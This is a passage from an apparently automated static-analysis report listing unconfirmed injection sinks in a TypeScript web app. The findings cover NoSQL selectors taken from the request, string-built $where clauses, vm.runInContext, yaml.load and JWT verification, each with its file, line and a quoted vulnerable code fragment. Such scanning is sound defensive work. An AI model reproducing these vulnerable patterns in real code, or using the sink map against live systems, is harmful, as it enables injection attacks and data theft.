**Blocker (why not resolved):** discovered nosqli sink shape at routes/order.ts:125 (signature 'mongo_query_with_req'): mongo_query_with_req: const deliveryMethodFromModel = await DeliveryModel.findOne({ where: {. The selector is request-derived with no visible ownership key -- HIGHER signal; a prover should drive it with an operator/object payload. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_4d82fb11 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const savedUser = await user.update({ username: req.body.username })` @ `routes/updateUserProfile.ts:38`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/updateUserProfile.ts:38 (triage: request_selector).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "request_selector"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/updateUserProfile.ts:38 (signature 'mongo_query_with_req'): mongo_query_with_req: const savedUser = await user.update({ username: req.body.username }). The selector is request-derived with no visible ownership key -- HIGHER signal; a prover should drive it with an operator/object payload. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_631fee47 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const card = await CardModel.destroy({ where: { id: req.params.id, Use` @ `routes/payment.ts:70`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/payment.ts:70 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/payment.ts:70 (signature 'mongo_query_with_req'): mongo_query_with_req: const card = await CardModel.destroy({ where: { id: req.params.id, Use. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_696fc96d — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const wallet = await WalletModel.findOne({ where: { UserId: req.body.U` @ `routes/deluxe.ts:25`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/deluxe.ts:25 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/deluxe.ts:25 (signature 'mongo_query_with_req'): mongo_query_with_req: const wallet = await WalletModel.findOne({ where: { UserId: req.body.U. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_69dc97e7 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `vm_run: const xmlDoc = vm.runInContext('libxml2.XmlDocument.fromString(data, {` @ `lib/xml.ts:38`
- strategy: `discovered/code_injection`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'vm_run' matched code_injection sink shape at lib/xml.ts:38.
    - data: `{"signature": "vm_run", "family": "code_injection", "triage": null}`

**Blocker (why not resolved):** discovered code_injection sink shape at lib/xml.ts:38 (signature 'vm_run'): vm_run: const xmlDoc = vm.runInContext('libxml2.XmlDocument.fromString(data, {. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_71c815be — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const address = await AddressModel.findOne({ where: { id: req.params.i` @ `routes/address.ts:18`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/address.ts:18 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/address.ts:18 (signature 'mongo_query_with_req'): mongo_query_with_req: const address = await AddressModel.findOne({ where: { id: req.params.i. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_76baafe1 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const address = await AddressModel.destroy({ where: { id: req.params.i` @ `routes/address.ts:29`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/address.ts:29 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/address.ts:29 (signature 'mongo_query_with_req'): mongo_query_with_req: const address = await AddressModel.destroy({ where: { id: req.params.i. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_7f87b5e7 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const user = await UserModel.findOne({ where: { id: req.body.UserId, r` @ `routes/deluxe.ts:19`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/deluxe.ts:19 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/deluxe.ts:19 (signature 'mongo_query_with_req'): mongo_query_with_req: const user = await UserModel.findOne({ where: { id: req.body.UserId, r. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_a2caf622 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `yaml_load: const codingChallengeInfos = yaml.load(await fs.readFile('./data/stati` @ `routes/vulnCodeSnippet.ts:90`
- strategy: `discovered/dos`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'yaml_load' matched dos sink shape at routes/vulnCodeSnippet.ts:90.
    - data: `{"signature": "yaml_load", "family": "dos", "triage": null}`

**Blocker (why not resolved):** discovered dos sink shape at routes/vulnCodeSnippet.ts:90 (signature 'yaml_load'): yaml_load: const codingChallengeInfos = yaml.load(await fs.readFile('./data/stati. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_a8d11fae — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: await ordersCollection.update({ _id: req.params.id }, { $set: { delive` @ `routes/orderHistory.ts:36`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/orderHistory.ts:36 (triage: request_selector).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "request_selector"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/orderHistory.ts:36 (signature 'mongo_query_with_req'): mongo_query_with_req: await ordersCollection.update({ _id: req.params.id }, { $set: { delive. The selector is request-derived with no visible ownership key -- HIGHER signal; a prover should drive it with an operator/object payload. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_d0f2a9d1 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const wallet = await WalletModel.findOne({ where: { UserId: req.body.U` @ `routes/wallet.ts:12`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/wallet.ts:12 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/wallet.ts:12 (signature 'mongo_query_with_req'): mongo_query_with_req: const wallet = await WalletModel.findOne({ where: { UserId: req.body.U. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_d53a53dd — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const method = await DeliveryModel.findOne({ where: { id: req.params.i` @ `routes/delivery.ts:34`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/delivery.ts:34 (triage: request_selector).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "request_selector"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/delivery.ts:34 (signature 'mongo_query_with_req'): mongo_query_with_req: const method = await DeliveryModel.findOne({ where: { id: req.params.i. The selector is request-derived with no visible ownership key -- HIGHER signal; a prover should drive it with an operator/object payload. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_e029bd21 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const wallet = await WalletModel.findOne({ where: { UserId: req.body.U` @ `routes/order.ts:148`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/order.ts:148 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/order.ts:148 (signature 'mongo_query_with_req'): mongo_query_with_req: const wallet = await WalletModel.findOne({ where: { UserId: req.body.U. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_f19c0c31 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `jwt_verify_publickey: export const verify = (token: string) => token ? (jws.verify as ((toke` @ `lib/insecurity.ts:55`
- strategy: `discovered/forged_jwt`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'jwt_verify_publickey' matched forged_jwt sink shape at lib/insecurity.ts:55.
    - data: `{"signature": "jwt_verify_publickey", "family": "forged_jwt", "triage": null}`

**Blocker (why not resolved):** discovered forged_jwt sink shape at lib/insecurity.ts:55 (signature 'jwt_verify_publickey'): jwt_verify_publickey: export const verify = (token: string) => token ? (jws.verify as ((toke. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_f5124a00 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const card = await CardModel.findOne({ where: { id: req.body.paymentId` @ `routes/deluxe.ts:35`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/deluxe.ts:35 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/deluxe.ts:35 (signature 'mongo_query_with_req'): mongo_query_with_req: const card = await CardModel.findOne({ where: { id: req.body.paymentId. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_f5723d23 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_where: return await db.reviewsCollection.find({ $where: 'this.product == ' + ` @ `routes/chat.ts:149`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_where' matched nosqli sink shape at routes/chat.ts:149 (triage: where_injection).
    - data: `{"signature": "mongo_where", "family": "nosqli", "triage": "where_injection"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/chat.ts:149 (signature 'mongo_where'): mongo_where: return await db.reviewsCollection.find({ $where: 'this.product == ' + . A $where clause runs server-side JS -- HIGH signal; needs a live injection prover. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_f5ee0688 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_where: db.reviewsCollection.find({ $where: 'this.product == ' + id }).then((r` @ `routes/showProductReviews.ts:36`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_where' matched nosqli sink shape at routes/showProductReviews.ts:36 (triage: where_injection).
    - data: `{"signature": "mongo_where", "family": "nosqli", "triage": "where_injection"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/showProductReviews.ts:36 (signature 'mongo_where'): mongo_where: db.reviewsCollection.find({ $where: 'this.product == ' + id }).then((r. A $where clause runs server-side JS -- HIGH signal; needs a live injection prover. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.
